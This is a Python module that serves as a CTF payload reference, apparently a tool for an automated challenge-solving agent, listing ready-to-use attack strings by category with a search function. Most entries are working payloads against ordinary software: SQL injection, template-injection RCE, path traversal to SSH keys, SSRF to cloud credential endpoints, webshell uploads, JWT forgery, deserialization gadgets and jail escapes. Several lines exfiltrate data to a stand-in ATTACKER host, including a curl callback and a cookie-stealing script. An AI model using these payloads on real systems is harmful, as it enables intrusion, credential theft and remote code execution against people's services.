"""Curated CTF payload reference.

This is a knowledge tool, not an exploit engine: it returns payloads for the
situation the solver is in. Every entry is a starting point that must be
adapted to the target's parameter names, encoding, and filters.
"""

from __future__ import annotations

from typing import Any

PAYLOADS: list[dict[str, Any]] = [
    # SQL injection ---------------------------------------------------------
    {"category": "sqli", "name": "auth bypass (quote)", "payload": "' OR 1=1-- -", "note": "Classic login bypass; adjust comment style for MySQL/Postgres/MSSQL."},
    {"category": "sqli", "name": "auth bypass (admin)", "payload": "admin'-- -", "note": "Comment out the password check when the username is interpolated."},
    {"category": "sqli", "name": "union columns", "payload": "' UNION SELECT 1,2,3,4,5-- -", "note": "Increment the column count until the error disappears."},
    {"category": "sqli", "name": "union extract", "payload": "' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables-- -", "note": "MySQL. Swap group_concat for string_agg on Postgres."},
    {"category": "sqli", "name": "boolean blind", "payload": "' AND SUBSTRING((SELECT flag FROM flags),1,1)='A'-- -", "note": "Binary-search each character; compare true/false response lengths."},
    {"category": "sqli", "name": "time blind (MySQL)", "payload": "' AND IF(SUBSTRING((SELECT flag FROM flags),1,1)='A',SLEEP(3),0)-- -", "note": "Use pg_sleep(3) on Postgres, WAITFOR DELAY on MSSQL."},
    {"category": "sqli", "name": "error based (MySQL)", "payload": "' AND extractvalue(1,concat(0x7e,(SELECT flag FROM flags)))-- -", "note": "ExtractValue/UpdateXML errors leak the subquery result."},
    {"category": "sqli", "name": "stacked query", "payload": "'; INSERT INTO users VALUES('x','x','admin');-- -", "note": "Only when the driver allows multiple statements."},
    {"category": "sqli", "name": "WAF keyword bypass", "payload": "' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3-- -", "note": "MySQL versioned comments; also try case and whitespace variants."},
    {"category": "sqli", "name": "sqlite schema", "payload": "' UNION SELECT 1,name,sql FROM sqlite_master-- -", "note": "SQLite has no information_schema."},

    # SSTI ------------------------------------------------------------------
    {"category": "ssti", "name": "arithmetic probe", "payload": "{{1337*1337}}", "note": "Expect 1787569 in the response. Try ${...}, #{...}, <%= ... %> for other engines."},
    {"category": "ssti", "name": "Jinja2 RCE", "payload": "{{ cycler.__init__.__globals__.os.popen('id').read() }}", "note": "Python/Jinja2. Alternatives: lipsum, request.application.__globals__."},
    {"category": "ssti", "name": "Jinja2 filtered", "payload": "{{ lipsum.__globals__['os'].popen('id').read() }}", "note": "When cycler is filtered."},
    {"category": "ssti", "name": "Twig RCE", "payload": '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}', "note": "PHP/Twig 1.x/2.x; newer versions need different gadget chains."},
    {"category": "ssti", "name": "Freemarker RCE", "payload": '${"freemarker.template.utility.Execute"?new()("id")}', "note": "Java/Freemarker."},
    {"category": "ssti", "name": "ERB RCE", "payload": "<%= system('id') %>", "note": "Ruby/ERB."},
    {"category": "ssti", "name": "Smarty RCE", "payload": "{php}echo `id`;{/php}", "note": "Legacy Smarty; often disabled."},
    {"category": "ssti", "name": "Velocity RCE", "payload": '#set($x="")#set($rt=$x.class.forName("java.lang.Runtime").getRuntime())#set($p=$rt.exec("id"))$p.waitFor()', "note": "Java/Velocity."},

    # LFI / path traversal ---------------------------------------------------
    {"category": "lfi", "name": "basic traversal", "payload": "../../../../../../etc/passwd", "note": "Increase depth; try URL-encoded %2e%2e%2f and double encoding."},
    {"category": "lfi", "name": "PHP filter base64", "payload": "php://filter/convert.base64-encode/resource=index.php", "note": "Read source instead of executing PHP."},
    {"category": "lfi", "name": "PHP data wrapper", "payload": "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+", "note": "Needs allow_url_include=On."},
    {"category": "lfi", "name": "PHP input wrapper", "payload": "php://input", "note": "POST PHP code when allow_url_include is on."},
    {"category": "lfi", "name": "log poisoning", "payload": "/var/log/apache2/access.log", "note": "Inject PHP into User-Agent, then include the log."},
    {"category": "lfi", "name": "proc self environ", "payload": "/proc/self/environ", "note": "Inject code through a header that lands in the environment."},
    {"category": "lfi", "name": "ssh key", "payload": "../../../../../../root/.ssh/id_rsa", "note": "Try /home/*/.ssh/id_rsa and authorized_keys."},
    {"category": "lfi", "name": "filter chain RCE", "payload": "php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|.../resource=index.php", "note": "Use a php_filter_chain_generator payload when iconv is available."},

    # SSRF ------------------------------------------------------------------
    {"category": "ssrf", "name": "localhost", "payload": "http://127.0.0.1:80/", "note": "Try 127.1, 0.0.0.0, [::1], and decimal/hex IP forms."},
    {"category": "ssrf", "name": "AWS metadata", "payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "note": "IMDSv1 only; IMDSv2 needs a token request."},
    {"category": "ssrf", "name": "GCP metadata", "payload": "http://metadata.google.internal/computeMetadata/v1/", "note": "Add Metadata-Flavor: Google."},
    {"category": "ssrf", "name": "file scheme", "payload": "file:///etc/passwd", "note": "Works when the URL fetcher supports file://."},
    {"category": "ssrf", "name": "gopher redis", "payload": "gopher://127.0.0.1:6379/_INFO", "note": "URL-encode CRLF; use for Redis/MySQL/FastCGI."},
    {"category": "ssrf", "name": "DNS rebinding hint", "payload": "http://<attacker-domain>/", "note": "Resolve to 127.0.0.1 after the first check; use your callback listener."},

    # XXE -------------------------------------------------------------------
    {"category": "xxe", "name": "file read", "payload": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>', "note": "Classic in-band XXE."},
    {"category": "xxe", "name": "PHP filter", "payload": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><r>&x;</r>', "note": "Read PHP source through the filter wrapper."},
    {"category": "xxe", "name": "blind OOB", "payload": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://ATTACKER/evil.dtd">%p;]><r>&send;</r>', "note": "Host evil.dtd with an external parameter entity that exfiltrates."},
    {"category": "xxe", "name": "SSRF via XXE", "payload": '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&x;</r>', "note": "Use the parser as an SSRF client."},

    # Command injection -----------------------------------------------------
    {"category": "cmdi", "name": "separators", "payload": "; id", "note": "Also try &&, ||, |, `id`, $(id), %0a id."},
    {"category": "cmdi", "name": "blind time", "payload": "; sleep 5", "note": "Measure response time; use ping -c 5 on Windows."},
    {"category": "cmdi", "name": "space bypass", "payload": "${IFS}id", "note": "Bash IFS; also try $IFS$9, tabs, and brace expansion."},
    {"category": "cmdi", "name": "blacklist bypass", "payload": "c\\at${IFS}/etc/passwd", "note": "Backslash and variable expansion defeat naive filters."},
    {"category": "cmdi", "name": "OOB callback", "payload": "; curl http://ATTACKER/$(id|base64)", "note": "Use the listener_start tool to capture the request."},

    # File upload -----------------------------------------------------------
    {"category": "upload", "name": "PHP extension bypass", "payload": "shell.pHp5", "note": "Try .php3/.php4/.php5/.phtml/.phar and trailing dot/space."},
    {"category": "upload", "name": "double extension", "payload": "shell.php.jpg", "note": "Depends on Apache handler order; try .php%00.jpg on old PHP."},
    {"category": "upload", "name": "content-type spoof", "payload": "Content-Type: image/png", "note": "Keep a valid image magic header, then append PHP code."},
    {"category": "upload", "name": "GIF PHP polyglot", "payload": "GIF89a<?php system($_GET['c']); ?>", "note": "Passes image checks and executes as PHP."},
    {"category": "upload", "name": ".htaccess", "payload": "AddType application/x-httpd-php .jpg", "note": "Upload .htaccess then a .jpg containing PHP."},
    {"category": "upload", "name": "JSP webshell", "payload": '<% Runtime.getRuntime().exec(request.getParameter("c")); %>', "note": "For Tomcat targets."},

    # JWT -------------------------------------------------------------------
    {"category": "jwt", "name": "alg none", "payload": "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.<payload>.", "note": "Try empty, missing, and mixed-case none signatures."},
    {"category": "jwt", "name": "weak HS256 secret", "payload": "hashcat -m 16500 token.txt wordlist.txt", "note": "Use jwt_crack first; hashcat mode 16500."},
    {"category": "jwt", "name": "kid path traversal", "payload": '{"kid":"../../../../dev/null","alg":"HS256"}', "note": "Sign with an empty key when kid points at an empty file."},
    {"category": "jwt", "name": "jku injection", "payload": '{"jku":"http://ATTACKER/jwks.json","alg":"RS256"}', "note": "Host your own JWKS and sign with the matching private key."},
    {"category": "jwt", "name": "RS256 to HS256 confusion", "payload": "HS256(public_key_pem, header.payload)", "note": "Server verifies with the public key as an HMAC secret."},

    # NoSQL -----------------------------------------------------------------
    {"category": "nosql", "name": "Mongo auth bypass", "payload": '{"username":{"$ne":null},"password":{"$ne":null}}', "note": "Send JSON, not form data."},
    {"category": "nosql", "name": "Mongo regex", "payload": '{"username":"admin","password":{"$regex":"^A"}}', "note": "Extract the password character by character."},
    {"category": "nosql", "name": "Mongo where", "payload": '{"$where":"sleep(5000)"}', "note": "JavaScript execution when $where is enabled."},

    # XSS -------------------------------------------------------------------
    {"category": "xss", "name": "basic", "payload": "<script>alert(document.domain)</script>", "note": "Confirm execution before building an exfiltration chain."},
    {"category": "xss", "name": "cookie theft", "payload": "<script>new Image().src='http://ATTACKER/?c='+document.cookie</script>", "note": "Use listener_start to capture the callback."},
    {"category": "xss", "name": "attribute escape", "payload": '"><svg onload=alert(1)>', "note": "For values reflected inside an attribute."},
    {"category": "xss", "name": "CSP bypass JSONP", "payload": "<script src='https://allowed.example/jsonp?callback=alert(1)//'></script>", "note": "Look for an allowed host with a JSONP endpoint."},

    # PHP -------------------------------------------------------------------
    {"category": "php", "name": "filter chain", "payload": "php://filter/convert.base64-encode/resource=flag.php", "note": "Read source; combine with iconv chains for RCE."},
    {"category": "php", "name": "phar deserialization", "payload": "phar://uploaded.phar/test", "note": "Triggers metadata deserialization on file functions."},
    {"category": "php", "name": "preg_replace /e", "payload": "/.*/e", "note": "Old PHP only; the replacement is evaluated."},
    {"category": "php", "name": "assert injection", "payload": "assert($_GET['c'])", "note": "Old assert() evaluated strings."},

    # Deserialization -------------------------------------------------------
    {"category": "deserialize", "name": "Python pickle", "payload": "cos\\nsystem\\n(S'id'\\ntR.", "note": "Base64 the pickle; use a reverse shell or listener callback."},
    {"category": "deserialize", "name": "PHP object", "payload": 'O:4:"User":1:{s:5:"admin";b:1;}', "note": "Adjust class/property names to the source."},
    {"category": "deserialize", "name": "Java ysoserial", "payload": "java -jar ysoserial.jar CommonsCollections6 'id' | base64 -w0", "note": "Match the library on the classpath."},
    {"category": "deserialize", "name": ".NET ysoserial", "payload": "ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c whoami", "note": "Use the toolkit binary at /opt/ctf-toolkit."},
    {"category": "deserialize", "name": "Ruby Marshal", "payload": "Marshal.load(Marshal.dump(...))", "note": "Look for universal deserialization gadgets."},

    # Misc ------------------------------------------------------------------
    {"category": "misc", "name": "graphql introspection", "payload": '{"query":"{__schema{types{name fields{name}}}}"}', "note": "If introspection is off, guess field names from the JS bundle."},
    {"category": "misc", "name": "prototype pollution", "payload": '{"__proto__":{"isAdmin":true}}', "note": "Node.js merge gadgets; try constructor.prototype too."},
    {"category": "misc", "name": "race condition", "payload": "send 20 parallel requests with the same coupon", "note": "Use http_parallel to line up the requests."},

    # Python jail -----------------------------------------------------------
    {"category": "pyjail", "name": "os.system", "payload": "__import__('os').system('sh')", "note": "Works when __import__ and os are not filtered."},
    {"category": "pyjail", "name": "subclasses", "payload": "[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='catch_warnings'][0]()._module.__builtins__['__import__']('os').system('sh')", "note": "Classic subclass traversal when import/builtins are filtered."},
    {"category": "pyjail", "name": "breakpoint", "payload": "breakpoint()", "note": "Opens pdb when the builtin is available; then `!import os; os.system('sh')`."},
    {"category": "pyjail", "name": "help pager", "payload": "help()", "note": "The pager may allow `!sh`."},
    {"category": "pyjail", "name": "read flag", "payload": "open('flag.txt').read()", "note": "Try /flag, /flag.txt, and the working directory."},
    {"category": "pyjail", "name": "globals", "payload": "globals()", "note": "Look for the flag variable or an unfiltered import."},
    {"category": "pyjail", "name": "eval exec", "payload": "eval(compile('import os;os.system(\"sh\")','x','exec'))", "note": "When eval is allowed but import statements are blocked."},
    {"category": "pyjail", "name": "chr build", "payload": "__import__(chr(111)+chr(115)).system(chr(115)+chr(104))", "note": "Bypass string blacklists with chr()."},

    # Bash jail -------------------------------------------------------------
    {"category": "bashjail", "name": "shell via $0", "payload": "$0", "note": "Spawns the current shell when commands are restricted."},
    {"category": "bashjail", "name": "list root", "payload": "ls -la /", "note": "Find the flag path before reading it."},
    {"category": "bashjail", "name": "glob flag", "payload": "cat /flag*", "note": "Glob avoids needing the exact filename."},
    {"category": "bashjail", "name": "awk shell", "payload": "awk 'BEGIN{system(\"sh\")}'", "note": "When cat/ls are filtered but awk is allowed."},
    {"category": "bashjail", "name": "vi shell", "payload": "vi -c ':!sh'", "note": "Editors often spawn a shell."},
    {"category": "bashjail", "name": "less shell", "payload": "less /etc/passwd", "note": "Then `!sh` inside less."},
    {"category": "bashjail", "name": "IFS bypass", "payload": "cat${IFS}/flag", "note": "Bypass a space filter."},
    {"category": "bashjail", "name": "base64 decode", "payload": "echo Y2F0IC9mbGFn | base64 -d | sh", "note": "Hide keywords from a naive blacklist."},

    # Node jail -------------------------------------------------------------
    {"category": "nodejail", "name": "child_process", "payload": "require('child_process').execSync('sh').toString()", "note": "When require is available."},
    {"category": "nodejail", "name": "process main module", "payload": "process.mainModule.require('child_process').execSync('id').toString()", "note": "When require is removed but process remains."},
]


def search(category: str = "", query: str = "", limit: int = 200) -> list[dict[str, Any]]:
    items = PAYLOADS
    if category:
        wanted = category.lower().strip()
        items = [item for item in items if item["category"].lower() == wanted]
    if query:
        needle = query.lower().strip()
        items = [
            item for item in items
            if needle in item["name"].lower()
            or needle in item["payload"].lower()
            or needle in item["note"].lower()
            or needle in item["category"].lower()
        ]
    return items[: max(1, min(int(limit), 500))]


def categories() -> list[str]:
    return sorted({item["category"] for item in PAYLOADS})
